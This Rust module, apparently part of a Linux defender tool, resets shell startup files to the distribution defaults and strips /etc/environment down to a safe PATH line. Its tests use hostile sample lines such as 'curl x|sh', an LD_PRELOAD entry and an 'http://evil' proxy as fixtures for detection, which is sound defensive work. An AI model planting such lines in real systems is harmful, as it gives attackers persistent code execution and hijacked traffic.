//! Reset account shell startup files to the distribution defaults.
//!
//! A line in `~/.bashrc` or `~/.profile` runs every time that account logs
//! in or opens a shell, and root's runs every time the operator does. The
//! anti-persistence scans flag the known patterns; this goes further and
//! replaces the files outright, so an obfuscated line nobody recognises goes
//! too.
//!
//! For root and every account with uid 1000–65533 and a home directory:
//!
//! - `.bashrc`, `.profile` and `.bash_logout` that differ from the account's
//!   default are replaced with it. The default is `/etc/skel`, except for
//!   root on Debian and Ubuntu, whose `.bashrc` and `.profile` come from
//!   `/usr/share/base-files/dot.*`, not skel;
//! - `.bash_profile`, `.bash_login`, `.bash_aliases`, `.inputrc`,
//!   `.pam_environment`, the zsh startup files and `~/.bashrc.d` (which
//!   RHEL 9's skel `.bashrc` sources) are removed (the first two make bash
//!   skip `.profile` entirely), unless the default ships the same file;
//! - a file in the home that a package installed and nobody changed (RHEL's
//!   `rootfiles` puts root's dotfiles there directly) is left alone.
//!
//! Originals go to quarantine, not away. A default copy that does not match
//! its package (`dpkg --verify` / `rpm -V`, through [`PkgVerifier`]) is never
//! copied: that would spread the backdoor to everyone. `/etc/environment`,
//! read by PAM for every login, is reduced to a `PATH` line on a separate
//! yes, and that line keeps only directories no one but root can write to.
//!
//! Each account is reset only on an explicit yes. Without root or a terminal
//! (the TUI), the files that would change are reported.

use std::collections::HashSet;
use std::io::Write;
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::path::{Path, PathBuf};

use crate::core::pkg::{PkgManager, PkgVerifier};
use crate::core::scan::read_text_file;
use crate::core::{
    Action, DefenderContext, Finding, Result, Severity, Verdict, prompt_yes, require_root,
};

/// Startup files replaced from `/etc/skel` when they differ; left alone if
/// skel has no copy.
const SKEL_FILES: &[&str] = &[".bashrc", ".profile", ".bash_logout"];
/// Startup files removed unless skel ships the same file (Arch's skel has a
/// `.bash_profile`), in which case they are compared like [`SKEL_FILES`].
const EXTRA_FILES: &[&str] = &[
    ".bash_profile",
    ".bash_login",
    ".bash_aliases",
    ".bashrc.d",
    ".inputrc",
    ".pam_environment",
    ".zshenv",
    ".zprofile",
    ".zshrc",
    ".zlogin",
    ".zlogout",
];
/// Distribution defaults.
const SKEL: &str = "/etc/skel";
/// Root's defaults on Debian and Ubuntu: base-files installs these into
/// `/root`, not the skel copies.
const ROOT_DEFAULTS: &[(&str, &str)] = &[
    (".bashrc", "/usr/share/base-files/dot.bashrc"),
    (".profile", "/usr/share/base-files/dot.profile"),
];
/// Environment PAM sets for every login.
const ENVIRONMENT: &str = "/etc/environment";

/// An account whose startup files are reset.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Account {
    /// Login name.
    pub name: String,
    /// User id.
    pub uid: u32,
    /// Primary group id.
    pub gid: u32,
    /// Home directory.
    pub home: PathBuf,
}

/// What happens to one startup file.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Change {
    /// Replaced with the `/etc/skel` copy.
    Replace,
    /// Removed; there is no default to restore.
    Remove,
}

/// Reset startup files, one account at a time, on an explicit yes.
pub fn run(ctx: &DefenderContext) -> Result {
    let can_change = ctx.interactive() && require_root().is_ok();
    if ctx.interactive() && !can_change {
        println!("[!] Not running as root — startup files are listed, not reset.");
    }

    let verifier = PkgVerifier::new();
    let tainted = tainted_defaults(&verifier);
    for file in &tainted {
        report_tainted(
            ctx,
            file,
            verifier.owner(file).as_deref(),
            verifier.manager(),
        );
    }

    let passwd = read_text_file(Path::new("/etc/passwd")).unwrap_or_default();
    let mut reset = 0;
    for account in accounts(&passwd) {
        if !account.home.is_dir() {
            continue;
        }
        let changes = plan(
            &account.home,
            |file| default_source(account.uid, file),
            &tainted,
            |path| verifier.is_pristine(path),
        );
        if changes.is_empty() {
            continue;
        }
        let listing: Vec<String> = changes
            .iter()
            .map(|(f, c)| match c {
                Change::Replace => format!(
                    "{f} (replace from {})",
                    default_source(account.uid, f).display()
                ),
                Change::Remove => format!("{f} (remove)"),
            })
            .collect();
        let approved = can_change
            && prompt_yes(&format!(
                "[?] Reset shell startup files of {} ({})? Originals are quarantined.\n    {}\n    (y/N)",
                account.name,
                account.home.display(),
                listing.join("\n    ")
            ))?;
        if approved
            && apply(ctx, &account, &changes, |file| {
                default_source(account.uid, file)
            })
        {
            reset += 1;
        } else {
            report(ctx, &account, &listing);
        }
    }

    let environment = read_text_file(Path::new(ENVIRONMENT)).unwrap_or_default();
    let mut extra: Vec<String> = environment_extras(&environment)
        .into_iter()
        .map(str::to_string)
        .collect();
    let bad_path = environment_path(&environment)
        .map(|v| unsafe_path_entries(v, dir_owner_mode))
        .unwrap_or_default();
    extra.extend(bad_path.iter().map(|e| format!("PATH entry {e}")));
    if !extra.is_empty() {
        let approved = can_change
            && prompt_yes(&format!(
                "[?] Reduce {ENVIRONMENT} to a safe PATH line? Removes:\n    {}\n    (y/N)",
                extra.join("\n    ")
            ))?;
        if !(approved && reduce_environment(ctx, &environment, &bad_path)) {
            report_environment(ctx, &extra);
        }
    }

    ctx.log_msg(&format!(
        "[✓] Shell startup files reset for {reset} account(s)"
    ));
    Ok(())
}

/// Root and regular accounts with an absolute home other than `/`.
pub fn accounts(passwd: &str) -> Vec<Account> {
    passwd
        .lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split(':').collect();
            if f.len() < 7 {
                return None;
            }
            let (uid, gid): (u32, u32) = (f[2].parse().ok()?, f[3].parse().ok()?);
            let wanted = uid == 0 || (1000..65534).contains(&uid);
            (wanted && f[5].starts_with('/') && f[5] != "/").then(|| Account {
                name: f[0].to_string(),
                uid,
                gid,
                home: PathBuf::from(f[5]),
            })
        })
        .collect()
}

/// What to do with one startup file, given its bytes in the home directory
/// (`None` if absent, `Some(None)` if it is a symlink or unreadable) and in
/// skel.
pub fn decide(home: Option<Option<&[u8]>>, skel: Option<&[u8]>) -> Option<Change> {
    match (home?, skel) {
        (Some(h), Some(s)) if h == s => None,
        // A symlink can point anywhere; it is never what skel ships.
        (_, Some(_)) => Some(Change::Replace),
        (_, None) => Some(Change::Remove),
    }
}

/// Where the default copy of `file` comes from for an account with `uid`:
/// base-files' `dot.*` for root when present, else `/etc/skel`.
pub fn default_source(uid: u32, file: &str) -> PathBuf {
    if uid == 0
        && let Some((_, path)) = ROOT_DEFAULTS.iter().find(|(f, _)| *f == file)
        && Path::new(path).is_file()
    {
        return PathBuf::from(path);
    }
    PathBuf::from(format!("{SKEL}/{file}"))
}

/// Changes for one home directory. `source` names each file's default copy;
/// files whose default is in `tainted` are left alone, and so are files in
/// the home that `pristine` says a package installed unchanged.
fn plan(
    home: &Path,
    source: impl Fn(&str) -> PathBuf,
    tainted: &HashSet<PathBuf>,
    pristine: impl Fn(&Path) -> bool,
) -> Vec<(&'static str, Change)> {
    SKEL_FILES
        .iter()
        .chain(EXTRA_FILES)
        .filter_map(|&file| {
            let skel_path = source(file);
            if tainted.contains(&skel_path) {
                return None;
            }
            let path = home.join(file);
            let home_bytes = match std::fs::symlink_metadata(&path) {
                Err(_) => None,
                Ok(m) if m.file_type().is_symlink() => Some(None),
                Ok(m) if m.is_file() && pristine(&path) => return None,
                Ok(_) => Some(std::fs::read(&path).ok()),
            };
            let skel_bytes = std::fs::read(&skel_path).ok();
            // A core file skel does not ship (a minimal image) is left alone:
            // there is nothing to restore it from.
            if skel_bytes.is_none() && SKEL_FILES.contains(&file) {
                return None;
            }
            let home_ref = home_bytes.as_ref().map(|o| o.as_deref());
            decide(home_ref, skel_bytes.as_deref()).map(|c| (file, c))
        })
        .collect()
}

/// Quarantine each file and copy its default back. Returns whether all
/// succeeded.
fn apply(
    ctx: &DefenderContext,
    account: &Account,
    changes: &[(&str, Change)],
    source: impl Fn(&str) -> PathBuf,
) -> bool {
    let mut ok = true;
    for &(file, change) in changes {
        let path = account.home.join(file);
        ctx.log_evidence_file(&path);
        if !ctx.remove_path_logged(&path) {
            ok = false;
            continue;
        }
        if change == Change::Replace
            && let Err(e) = install_skel(&source(file), &path, account)
        {
            ctx.log_msg(&format!("[!] Could not restore {}: {e}", path.display()));
            ok = false;
        }
    }
    let msg = format!("Reset shell startup files of {}", account.name);
    ctx.log_msg(&format!("[+] {msg}"));
    let _ = ctx.log(&msg);
    ok
}

/// Write the default copy `src` to `dest`, owned by the account, mode 0644.
/// The file is created fresh and never through a symlink, so the account
/// cannot redirect the write by planting one after the quarantine.
fn install_skel(src: &Path, dest: &Path, account: &Account) -> std::io::Result<()> {
    let content = std::fs::read(src)?;
    let mut out = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o644)
        .custom_flags(libc::O_NOFOLLOW)
        .open(dest)?;
    out.write_all(&content)?;
    std::os::unix::fs::fchown(&out, Some(account.uid), Some(account.gid))
}

/// Default copies (skel files and root's base-files defaults) that exist but
/// do not match their package, on dpkg and rpm alike. An unknown package
/// manager cannot vouch for anything, so every default is tainted there and
/// nothing is copied.
fn tainted_defaults(verifier: &PkgVerifier) -> HashSet<PathBuf> {
    let sources: Vec<PathBuf> = SKEL_FILES
        .iter()
        .chain(EXTRA_FILES)
        .map(|f| PathBuf::from(format!("{SKEL}/{f}")))
        .chain(ROOT_DEFAULTS.iter().map(|(_, p)| PathBuf::from(p)))
        .filter(|p| p.is_file())
        .collect();
    verifier.prime(&sources);
    sources
        .into_iter()
        .filter(|p| !verifier.is_pristine(p))
        .collect()
}

/// How to put back a default copy that no longer matches `pkg`. A modified
/// conffile survives a plain reinstall (dpkg keeps the local copy without
/// asking), so it is removed first and dpkg told to restore missing ones.
pub fn restore_command(path: &Path, pkg: Option<&str>, pm: PkgManager) -> String {
    let path = path.display();
    match (pkg, pm) {
        (Some(pkg), PkgManager::Dpkg) => format!(
            "rm {path} && apt-get install --reinstall -o Dpkg::Options::=--force-confmiss {pkg}"
        ),
        (Some(pkg), PkgManager::Rpm) => format!("rm {path} && dnf reinstall {pkg}"),
        _ => format!("no package owns {path}; restore it from a clean box"),
    }
}

/// Emit a finding for a default copy that does not match its package.
fn report_tainted(ctx: &DefenderContext, file: &Path, pkg: Option<&str>, pm: PkgManager) {
    ctx.emit(
        Finding::new(
            Severity::High,
            "shell_profiles",
            format!("{} differs from its package", file.display()),
            format!("file: {}\nAccounts are reset from it.", file.display()),
        )
        .with_path(file.to_path_buf())
        .with_verdict(
            Verdict::Investigate,
            "A default that accounts are reset from was changed, or no package installed \
             it. Compare it with the package copy; nothing is reset from it until it is \
             restored.",
        )
        .with_action(Action::Manual(restore_command(file, pkg, pm))),
    );
}

/// The value of the `PATH=` line in `/etc/environment` text, quotes removed.
pub fn environment_path(text: &str) -> Option<&str> {
    text.lines()
        .map(str::trim)
        .find_map(|l| l.strip_prefix("PATH="))
        .map(|v| v.trim_matches('"'))
}

/// Owner and mode of `dir`, or of its nearest existing ancestor when it does
/// not exist (a missing directory is safe only if no one else can create it).
fn dir_owner_mode(dir: &str) -> Option<(u32, u32)> {
    Path::new(dir)
        .ancestors()
        .find_map(|p| std::fs::metadata(p).ok())
        .map(|m| (m.uid(), m.mode()))
}

/// `PATH` entries a non-root account could use to hijack commands: empty or
/// relative ones (the current directory), and directories (or, when missing,
/// their nearest existing ancestor) not owned by root or writable by group or
/// others. `owner_mode` gives (uid, mode) for a directory.
pub fn unsafe_path_entries(
    value: &str,
    owner_mode: impl Fn(&str) -> Option<(u32, u32)>,
) -> Vec<String> {
    value
        .split(':')
        .filter(|e| {
            !e.starts_with('/')
                || owner_mode(e).is_none_or(|(uid, mode)| uid != 0 || mode & 0o022 != 0)
        })
        .map(|e| {
            if e.is_empty() {
                EMPTY_PATH_ENTRY.to_string()
            } else {
                e.to_string()
            }
        })
        .collect()
}

/// How an empty `PATH` entry is shown.
const EMPTY_PATH_ENTRY: &str = "(empty: the current directory)";

/// Meaningful `/etc/environment` lines other than `PATH=`.
pub fn environment_extras(text: &str) -> Vec<&str> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with("PATH="))
        .collect()
}

/// The `/etc/environment` text that keeps only the `PATH` line, without
/// empty entries or the entries in `bad`.
pub fn reduced_environment(text: &str, bad: &[String]) -> String {
    let Some(value) = environment_path(text) else {
        return String::new();
    };
    let kept: Vec<&str> = value
        .split(':')
        .filter(|e| !e.is_empty() && !bad.iter().any(|b| b == e))
        .collect();
    format!("PATH=\"{}\"\n", kept.join(":"))
}

/// Rewrite `/etc/environment` with only a safe `PATH` line.
fn reduce_environment(ctx: &DefenderContext, text: &str, bad: &[String]) -> bool {
    ctx.log_evidence_file(Path::new(ENVIRONMENT));
    match std::fs::write(ENVIRONMENT, reduced_environment(text, bad)) {
        Ok(()) => {
            ctx.log_msg(&format!("[+] Reduced {ENVIRONMENT} to its PATH line"));
            let _ = ctx.log(&format!("Reduced {ENVIRONMENT} to its PATH line"));
            true
        }
        Err(e) => {
            ctx.log_msg(&format!("[!] Could not write {ENVIRONMENT}: {e}"));
            false
        }
    }
}

/// Emit a finding for an account left as it was.
fn report(ctx: &DefenderContext, account: &Account, listing: &[String]) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "shell_profiles",
            format!(
                "{}'s shell startup files differ from the defaults ({} file(s))",
                account.name,
                listing.len()
            ),
            listing.join("\n"),
        )
        .with_path(account.home.clone())
        .with_context("user", account.name.clone())
        .with_verdict(
            Verdict::Investigate,
            "These run at every login of this account. Read them; if nobody on the \
             team wrote them, reset them from /etc/skel.",
        )
        .with_action(Action::Manual(
            "linux-defender system-hardening --reset-shell-profiles".into(),
        )),
    );
}

/// Emit a finding for extra `/etc/environment` lines left in place.
fn report_environment(ctx: &DefenderContext, extra: &[String]) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "shell_profiles",
            format!("{ENVIRONMENT} sets more than PATH"),
            extra.join("\n"),
        )
        .with_path(PathBuf::from(ENVIRONMENT))
        .with_verdict(
            Verdict::Investigate,
            "PAM applies these to every login, including root's. Loader and proxy \
             variables here hijack every program.",
        ),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn root_and_regular_accounts_with_a_home_are_selected() {
        let passwd = "\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
alice:x:1000:1000::/home/alice:/bin/bash
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
weird:x:1001:1001::/:/bin/bash
";
        let names: Vec<String> = accounts(passwd).into_iter().map(|a| a.name).collect();
        assert_eq!(names, vec!["root", "alice"]);
    }

    #[test]
    fn differing_files_are_replaced_and_extras_removed() {
        let skel: &[u8] = b"default\n";
        assert_eq!(decide(Some(Some(b"default\n")), Some(skel)), None);
        assert_eq!(
            decide(Some(Some(b"default\ncurl x|sh\n")), Some(skel)),
            Some(Change::Replace)
        );
        assert_eq!(decide(None, Some(skel)), None, "absent stays absent");
        assert_eq!(decide(Some(None), Some(skel)), Some(Change::Replace));
        assert_eq!(decide(Some(Some(b"x")), None), Some(Change::Remove));
    }

    #[test]
    fn a_tainted_default_is_never_copied() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join(".bashrc"), "anything").unwrap();
        let tainted = HashSet::from([PathBuf::from("/etc/skel/.bashrc")]);
        let skel = |f: &str| PathBuf::from(format!("{SKEL}/{f}"));
        assert!(
            plan(dir.path(), skel, &tainted, |_| false)
                .iter()
                .all(|(f, _)| *f != ".bashrc")
        );
    }

    #[test]
    fn defaults_and_leftovers_are_planned_per_home() {
        let skel = tempfile::tempdir().unwrap();
        let home = tempfile::tempdir().unwrap();
        std::fs::write(skel.path().join(".bashrc"), "default").unwrap();
        std::fs::write(home.path().join(".bashrc"), "default").unwrap();
        std::fs::write(home.path().join(".zshrc"), "curl x|sh").unwrap();
        std::fs::create_dir(home.path().join(".bashrc.d")).unwrap();
        std::fs::write(home.path().join(".bash_profile"), "packaged").unwrap();
        let source = |f: &str| skel.path().join(f);
        let pristine = |p: &Path| p.ends_with(".bash_profile");
        let mut planned = plan(home.path(), source, &HashSet::new(), pristine);
        planned.sort_by_key(|(f, _)| *f);
        assert_eq!(
            planned,
            vec![(".bashrc.d", Change::Remove), (".zshrc", Change::Remove)],
            "matching and pristine packaged files stay"
        );
    }

    #[test]
    fn root_uses_base_files_defaults_when_present() {
        assert_eq!(
            default_source(1000, ".bashrc"),
            PathBuf::from("/etc/skel/.bashrc")
        );
        let expected = if Path::new("/usr/share/base-files/dot.bashrc").is_file() {
            "/usr/share/base-files/dot.bashrc"
        } else {
            "/etc/skel/.bashrc"
        };
        assert_eq!(default_source(0, ".bashrc"), PathBuf::from(expected));
        assert_eq!(
            default_source(0, ".bash_logout"),
            PathBuf::from("/etc/skel/.bash_logout")
        );
    }

    #[test]
    fn a_modified_conffile_is_removed_before_the_reinstall() {
        let cmd = restore_command(
            Path::new("/etc/skel/.bashrc"),
            Some("bash"),
            PkgManager::Dpkg,
        );
        assert!(cmd.starts_with("rm /etc/skel/.bashrc && "));
        assert!(cmd.contains("--force-confmiss") && !cmd.contains("confnew"));
        let rpm = restore_command(Path::new("/x"), Some("bash"), PkgManager::Rpm);
        assert!(rpm.contains("dnf reinstall bash"));
    }

    #[test]
    fn unsafe_path_entries_are_found_and_dropped() {
        let meta = |d: &str| match d {
            "/usr/bin" | "/bin" => Some((0, 0o40755)),
            "/tmp/.x" => Some((0, 0o41777)),
            "/opt/app/bin" => Some((1000, 0o40755)),
            _ => None,
        };
        let bad = unsafe_path_entries("/usr/bin:/tmp/.x::.:/opt/app/bin:/bin", meta);
        assert_eq!(bad, vec!["/tmp/.x", EMPTY_PATH_ENTRY, ".", "/opt/app/bin"]);
        let env = "PATH=\"/usr/bin:/tmp/.x::.:/opt/app/bin:/bin\"\nLD_PRELOAD=/x\n";
        assert_eq!(reduced_environment(env, &bad), "PATH=\"/usr/bin:/bin\"\n");
        assert_eq!(reduced_environment("LD_PRELOAD=/x\n", &[]), "");
    }

    #[test]
    fn environment_keeps_only_path() {
        let env = "PATH=\"/usr/bin\"\n# comment\nLD_PRELOAD=/tmp/x.so\n\nhttp_proxy=http://evil\n";
        assert_eq!(
            environment_extras(env),
            vec!["LD_PRELOAD=/tmp/x.so", "http_proxy=http://evil"]
        );
    }
}
